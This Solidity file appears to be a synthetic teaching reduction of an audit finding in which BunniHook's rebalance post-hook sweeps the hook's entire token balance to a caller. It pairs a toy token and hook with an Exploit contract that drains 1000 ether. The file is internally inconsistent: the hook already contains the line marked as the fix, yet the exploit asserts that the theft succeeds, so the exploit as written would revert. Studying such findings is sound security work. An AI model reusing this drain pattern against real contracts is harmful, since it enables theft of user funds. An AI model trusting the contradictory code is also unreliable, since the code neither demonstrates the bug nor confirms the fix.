// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*  BunniHook — rebalance sweeps the hook's whole token balance
    (Pashov, finding #43544)
    SYNTHETIC, cheatcode-free reduction for the EVM Playground.
    Root cause: rebalanceOrderPostHook treats balanceOf(this) as the swap
    output. Bids and rents already sitting on the hook are part of that balance. */

contract BunniToken {
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        totalSupply += amount;
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract BunniHook {
    uint256 public swept;
    uint256 public outputBalanceBefore;
    bool public outputBalanceSnapshotted;

    function rebalanceOrderPreHook(address currency) external {
        outputBalanceBefore = BunniToken(currency).balanceOf(address(this));
        outputBalanceSnapshotted = true;
    }

    function rebalanceOrderPostHook(address currency, address hub) external returns (uint256 orderOutputAmount) {
        BunniToken token = BunniToken(currency);
        uint256 balanceBefore = outputBalanceSnapshotted
            ? outputBalanceBefore
            : token.balanceOf(address(this));
        orderOutputAmount = token.balanceOf(address(this)) - balanceBefore; // FIX: forward only the balance increase
        token.transfer(hub, orderOutputAmount);
        swept = orderOutputAmount;
        outputBalanceSnapshotted = false;
    }

    function rebalanceReceived(address currency, address hub, uint256 received) external returns (uint256) {
        BunniToken(currency).transfer(hub, received);
        return received;
    }
}

contract Exploit {
    BunniToken public token;
    BunniHook public hook;
    uint256 public stolen;

    constructor() {
        token = new BunniToken();
        hook = new BunniHook();
        token.mint(address(hook), 1000 ether);
    }

    function run() external {
        address attacker = msg.sender;
        uint256 bids = token.balanceOf(address(hook));
        stolen = hook.rebalanceOrderPostHook(address(token), attacker);
        require(bids == 1000 ether, "bids");
        require(stolen == 1000 ether, "swept");
        require(token.balanceOf(attacker) == 1000 ether, "attacker");
        require(token.balanceOf(address(hook)) == 0, "hook empty");
    }
}
